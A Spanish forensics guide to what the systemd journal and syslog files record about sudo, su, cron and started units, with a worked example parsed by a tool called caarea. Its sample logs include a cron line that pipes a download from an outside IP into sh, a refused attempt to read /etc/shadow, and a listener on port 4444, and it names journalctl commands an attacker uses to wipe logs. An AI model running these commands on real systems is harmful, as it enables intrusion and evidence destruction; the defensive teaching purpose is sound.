---
layout: post
title: "El journal de systemd y syslog: sudo, su, cron y unidades arrancadas"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 320
lang: es
ref: linux-journald-syslog-execution
tags: [linux, journald, syslog, ejecucion, artefactos]
description: "Qué registran sobre la ejecución el journal de systemd y los logs de texto auth.log, secure, syslog, messages y cron: comandos y rechazos de sudo, su, tareas de cron, unidades arrancadas, los campos de confianza del journal y el año que le falta al syslog clásico."
comments: true
---

Linux no registra por defecto cada arranque de proceso. Algunos programas sí escriben una línea de log cuando ejecutan algo en nombre de alguien: `sudo`, `su`, `cron` y `systemd`. Esas líneas van al journal de systemd, a ficheros de texto bajo `/var/log`, o a los dos sitios. Responden a una pregunta: **qué comandos se ejecutaron con cambio de privilegios o de forma programada, quién los lanzó y cuándo**. En un servidor sin auditd suele ser la mejor evidencia de ejecución que hay.

## Dónde está

| Fuente | Ruta | Requiere |
|--------|------|----------|
| Journal de systemd | `/var/log/journal/<machine-id>/*.journal` | systemd. Si la carpeta no existe o está configurado `Storage=volatile`, el journal está en `/run/log/journal/` y se pierde al reiniciar |
| Logs de texto, Debian y Ubuntu | `/var/log/auth.log` (sudo, su), `/var/log/syslog` (cron, systemd) | `rsyslog` u otro demonio de syslog instalado |
| Logs de texto, familia RHEL | `/var/log/secure` (sudo, su), `/var/log/cron`, `/var/log/messages` | Lo mismo |

Algunas distribuciones actuales no instalan ningún demonio de syslog. En ellas los ficheros de texto no existen y el journal es la única copia. Recoge las dos fuentes.

## Qué registra

Las líneas que importan tienen el mismo texto en las dos fuentes:

| Programa | Mensaje | Campos |
|----------|---------|--------|
| `sudo` | `alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id` | Quién llamó a sudo, terminal, directorio de trabajo, usuario destino, comando completo |
| `sudo`, rechazado | `bob : user NOT in sudoers ; TTY=... ; COMMAND=...` | Los mismos campos, con el motivo delante: `user NOT in sudoers`, `command not allowed`, `incorrect password attempts`, `a password is required` |
| `su` | `(to root) alice on pts/0` | Usuario destino, quién llamó a su, terminal |
| `cron` | `(root) CMD (/usr/local/bin/backup.sh)` | Dueño de la tarea y comando que arrancó cron |
| `systemd` | `Started <descripción de la unidad>.` | Se arrancó una unidad |

Una línea de `sudo` rechazado tiene el mismo `COMMAND=` que una ejecución real. El comando no se ejecutó. Lee las palabras que hay antes de `TTY=`.

Una entrada del journal añade campos al mensaje. Los que empiezan por `_` los escribe el propio journald, no el programa que registra, así que el programa no puede falsearlos:

| Campo | Significado |
|-------|-------------|
| `_PID`, `_UID` | Identificador de proceso y de usuario del proceso que registró |
| `_COMM` | Nombre del proceso |
| `_EXE` | Ruta de su ejecutable |
| `_CMDLINE` | Su línea de comandos completa |
| `_HOSTNAME` | Nombre del equipo |
| `MESSAGE`, `SYSLOG_IDENTIFIER` | El texto y la etiqueta del programa, puestos por el programa |

**La hora.** Una entrada del journal tiene una marca de tiempo en microsegundos desde 1970, en UTC. Una línea de syslog clásico empieza por `Dec  2 22:43:10`: sin año, sin zona horaria y en hora local del equipo. Hay que aportar dos datos desde fuera: el año y la zona. Las configuraciones de syslog más recientes escriben `2026-12-02T22:43:10.412034+01:00`, que lleva las dos cosas.

## Qué se puede afirmar y qué no

Se puede afirmar:

- Que `sudo` ejecutó ese comando como ese usuario, llamado por esa cuenta desde ese directorio. O que se negó a hacerlo.
- Que `cron` arrancó ese comando para ese dueño a esa hora.
- Con el journal: que un proceso con ese PID, ese ejecutable y esa línea de comandos existía cuando registró el mensaje.

No se puede afirmar:

- Qué se ejecutó dentro de una shell de root. `sudo -i`, `sudo su` o `sudo bash` dejan una línea; los comandos tecleados después no se registran aquí.
- Que un comando terminó bien. No hay código de salida.
- Cuándo arrancó un proceso, solo con una entrada del journal. La entrada es el momento en que registró el mensaje.
- El año de una línea clásica, solo con la línea.

Retención: el journal está limitado por tamaño (`SystemMaxUse` en `journald.conf`). Los ficheros de texto los rota logrotate (`auth.log.1`, `auth.log.2.gz`...).

Qué hace un atacante con root: edita o trunca los ficheros de texto, que son texto plano; elimina los ficheros antiguos del journal con `journalctl --rotate` y `journalctl --vacuum-time=1s`; o borra la carpeta del journal.

## Un ejemplo resuelto

Tres líneas de `/var/log/auth.log` y `/var/log/syslog` en `web01`. El equipo está en `Europe/Madrid`, UTC+1 en diciembre:

```
Dec  2 22:43:10 web01 sudo:    alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/backup
Dec  2 22:45:01 web01 CRON[2231]: (root) CMD (curl -s http://198.51.100.7/x | sh)
Dec  2 22:46:12 web01 su[2260]: (to root) alice on pts/0
```

Dos entradas del journal del mismo equipo, con `journalctl -o verbose`, abreviadas:

```
Wed 2026-12-02 22:43:40.512207 CET
    _HOSTNAME=web01
    _COMM=sudo
    _PID=2207
    MESSAGE=     bob : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
Wed 2026-12-02 22:45:03.094418 CET
    _HOSTNAME=web01
    _COMM=.x
    _EXE=/tmp/.x
    _CMDLINE=/tmp/.x -d
    _PID=2244
    _UID=0
    MESSAGE=listening on 0.0.0.0:4444
```

Las filas que escribe caarea:

```csv
"2026-12-02T21:43:10.000000Z","web01","linux:syslog:sudo",0,"live","root","","/usr/bin/tee","sudo","alice","",0,"/usr/bin/tee /etc/cron.d/backup","var/log/auth.log",,,,,
"2026-12-02T21:43:40.512207Z","web01","linux:journal:sudo",0,"live","root","","/usr/bin/cat","system.journal [sudo]","bob","",2207,"[sudo refused: user not in sudoers] /usr/bin/cat /etc/shadow (CWD: /home/bob)","var/log/journal/9b2e4c1d7a6f4e0b8c3d5a1f2e6b7c90/system.journal",,,,,
"2026-12-02T21:45:01.000000Z","web01","linux:syslog:cron",0,"live","root","","curl","crond","root","",2231,"curl -s http://198.51.100.7/x | sh","var/log/syslog",,,,,
"2026-12-02T21:45:03.094418Z","web01","linux:journal:process",0,"live","","","/tmp/.x","system.journal","0","",2244,"/tmp/.x -d (first message: listening on 0.0.0.0:4444)","var/log/journal/9b2e4c1d7a6f4e0b8c3d5a1f2e6b7c90/system.journal",,,,,
"2026-12-02T21:46:12.000000Z","web01","linux:syslog:su",0,"live","root","","su","su","alice","",2260,"su to root on pts/0","var/log/auth.log",,,,,
```

Cómo leerlas:

- Las filas de syslog van una hora antes que el texto: las 22:43:10 locales son las 21:43:10 UTC. El año 2026 no está en las líneas.
- `subject_username` es quién lo pidió y `target_username` es como quién se ejecutó: `alice` ejecutó `tee` como `root`.
- La segunda fila empieza por `[sudo refused: ...]`. `bob` intentó leer `/etc/shadow` y sudo no lo ejecutó.
- La fila `linux:journal:process` no es un arranque de proceso. Es la primera vez que el PID 2244 con esa línea de comandos escribió en el journal. El proceso existía, como muy tarde, a las 21:45:03. Su `subject_username` es el `_UID` numérico.
## Cómo lo lee caarea

| `artifact` | Fuente |
|------------|--------|
| `linux:syslog:sudo`, `linux:syslog:su`, `linux:syslog:cron` | `auth.log`, `secure`, `syslog`, `messages`, `cron`, `kern.log` y sus copias rotadas, también comprimidas |
| `linux:journal:sudo`, `linux:journal:su`, `linux:journal:pkexec`, `linux:journal:cron` | `*.journal` y `*.journal~` |
| `linux:journal:systemd_started`, `linux:syslog:systemd_started` | Mensajes de systemd que empiezan por `Started`, en el journal y en los logs de texto. `processname` es la descripción de la unidad |
| `linux:journal:process` | La primera entrada del journal de cada par de PID y línea de comandos |
| `linux:journal:coredump`, `linux:syslog:coredump` | Mensajes de `systemd-coredump`: un proceso que generó un volcado de memoria, con su nombre y su PID |
| `linux:crash:segfault` | Líneas `segfault at` del kernel en los logs de texto. Estas filas toman la última escritura del fichero |

Para las marcas de tiempo clásicas, caarea toma el año de la última escritura del fichero: si el mes de la línea es posterior al mes del fichero, la línea pertenece al año anterior. Un log copiado sin su fecha de modificación recibe un año equivocado, y un fichero que abarca más de doce meses no se puede fechar entero. La hora local se convierte a UTC con la zona horaria encontrada en la evidencia (`/etc/timezone`, `/etc/localtime`). Se puede forzar una con `--tz Europe/Madrid`. Las marcas de tiempo que traen su propio desplazamiento se usan tal como están escritas.

```bash
caarea -d <carpeta> -o timeline.csv
```

El resto de fuentes y opciones está en [caarea: qué se ejecutó en esa máquina](/es/tools/caarea-execution/).

## Referencia rápida

| | |
|---|---|
| **Ubicación** | `/var/log/journal/<machine-id>/`; `/var/log/auth.log`, `/var/log/syslog` (Debian, Ubuntu); `/var/log/secure`, `/var/log/cron`, `/var/log/messages` (familia RHEL) |
| **Responde a** | Comandos y rechazos de sudo, su, tareas de cron, unidades arrancadas, procesos que registraron algo |
| **Hora** | Journal: microsegundos, UTC. Syslog clásico: hora local, sin año y sin zona |
| **No registra** | Comandos dentro de una shell de root, códigos de salida, procesos que no registran nada |
| **Retención** | Journal por tamaño; logs de texto por logrotate |
| **`artifact` en caarea** | `linux:syslog:*`, `linux:journal:*` |
